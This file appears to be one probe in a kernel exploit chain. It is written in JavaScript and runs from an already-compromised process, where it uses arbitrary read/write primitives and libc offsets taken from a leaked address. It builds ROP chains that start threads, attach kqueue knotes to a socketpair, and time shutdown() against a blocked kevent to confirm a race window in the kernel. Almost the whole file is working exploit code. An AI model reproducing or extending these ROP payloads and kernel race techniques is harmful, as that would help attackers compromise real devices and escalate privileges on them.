// probe120 — bracket the shutdown with timestamps to prove concurrency.
//
// probe118 compared T1-after-shutdown with T2-after-kevent; T2's kevent return
// path is longer, so tsB > tsA does not by itself prove serialization.
//
// This probe records:
//   T1: clock_gettime -> tsBefore ; shutdown(S) ; clock_gettime -> tsAfter
//   T2: blocked in kevent(kq on S) ; on wake clock_gettime -> tsB
// and attaches the waiter kqueue last (SLIST head, walked first) after a
// buffer of knotes, so the shutdown's knote loop is long enough for T2 to run.
// tsBefore < tsB < tsAfter  => the waiter ran inside the syscall window.
const P120_CLOCK_MONOTONIC = 4;
const P120_BUF = 50;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const SOCKPAIR = b + 0x1cb00;
  const NLC = b + 0x1d570;
  const KQUEUE = b + 0x1d2d0;
  const KEVENT = b + 0x1b4b0;
  const THR = b + 0x1d470;
  const THR_EXIT = b + 0x1b6d0;
  const MOV_EDI = native_context.module + 0x25b5a51;
  const STORE_EDI = b + 0x2bc07;
  const WRAP = t.syscall_wrapper;

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const emit = (H, words) => {
    for (let i = 0; i < words.length; i++) write64(H + i * 8, words[i]);
  };
  const mkThread = (st, size) => {
    const tls = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const p = m(0x68);
    write64(p, t.pop_rax);
    write64(p + 0x10, st);
    write64(p + 0x18, size);
    write64(p + 0x20, tls);
    write64(p + 0x30, ct);
    write64(p + 0x38, pt);
    return p;
  };

  const sv = m(16);
  write32(sv + 8, 0xffffffff);
  const ch = m(0x20);
  write16(ch + 8, -1);
  write16(ch + 10, 1);
  const scratch = m(8);
  const evbuf = m(0x20);
  const tsBefore = m(16);
  const tsAfter = m(16);
  const tsB = m(16);
  const ts3 = m(16);
  write64(ts3, 0);
  write64(ts3 + 8, 2000000);
  const ts4 = m(16);
  write64(ts4, 0);
  write64(ts4 + 8, 5000000);

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;
  const sleep = (ptr, tag) => calls.push({ rax: 240, address: WRAP, args: [ptr, 0, 0, 0, 0, 0], tag });
  const clock = (dst) =>
    calls.push({ rax: 232, address: WRAP, args: [P120_CLOCK_MONOTONIC, dst, 0, 0, 0, 0], tag: 'clock' });

  calls.push({ address: SOCKPAIR, args: [1, 1, 0, sv], tag: 'sp' });
  calls.push({ address: NLC, args: [-1, 0x20000024, sv, 12], tag: 'link24' });

  // buffer knotes first
  const st0 = m(0x6000);
  const H0 = st0 + 0x2000;
  const w0 = [];
  for (let i = 0; i < P120_BUF; i++) {
    w0.push(
      KQUEUE,
      t.pop_rdi, scratch, t.store_rax,
      t.pop_rdi, sv, MOV_EDI,
      t.pop_rsi, ch, STORE_EDI,
      t.pop_rdi, scratch, MOV_EDI,
      t.pop_rdx, 1, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
      KEVENT,
    );
  }
  w0.push(t.pop_rdi, 0, THR_EXIT);
  emit(H0, w0);
  const pSetup = mkThread(st0, 0x2000);

  // waiter kqueue attached last (head)
  const kqSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kq' });
  {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rdi, sv, MOV_EDI,
        t.pop_rsi, ch, STORE_EDI,
        t.pop_rdi, kqSlot, MOV_EDI,
        t.pop_rdx, 1, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
        KEVENT,
        t.pop_rdi, self, t.store_rax,
      ],
      tag: 'attach',
    });
  }

  // T2: block, timestamp
  const st2 = m(0x800);
  emit(st2 + 0x400, [
    t.pop_rax, 363,
    t.pop_rdi, kqSlot, MOV_EDI,
    t.pop_rsi, 0, t.pop_rdx, 0,
    t.pop_rcx, evbuf, t.pop_r8, 1, t.pop_r9, 0,
    KEVENT,
    t.pop_rax, 232,
    t.pop_rdi, P120_CLOCK_MONOTONIC, t.pop_rsi, tsB,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
    WRAP,
    t.pop_rdi, 0, THR_EXIT,
  ]);
  const pWait = mkThread(st2, 0x400);

  calls.push({ address: THR, args: [pSetup, 0x68], tag: 'thr_setup' });
  sleep(ts3, 'settle_setup');
  calls.push({ address: THR, args: [pWait, 0x68], tag: 'thr_wait' });
  sleep(ts3, 'settle_wait');

  // main performs the bracket + shutdown
  clock(tsBefore);
  {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rax, 134,
        t.pop_rdi, sv, MOV_EDI,
        t.pop_rsi, 2,
        t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
        WRAP,
        t.pop_rdi, self, t.store_rax,
      ],
      tag: 'shutdown',
    });
  }
  clock(tsAfter);
  sleep(ts4, 'tail');
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'before', addr: tsBefore, length: 16 },
    { tag: 'after', addr: tsAfter, length: 16 },
    { tag: 'tsB', addr: tsB, length: 16 },
  ];
  return calls;
}
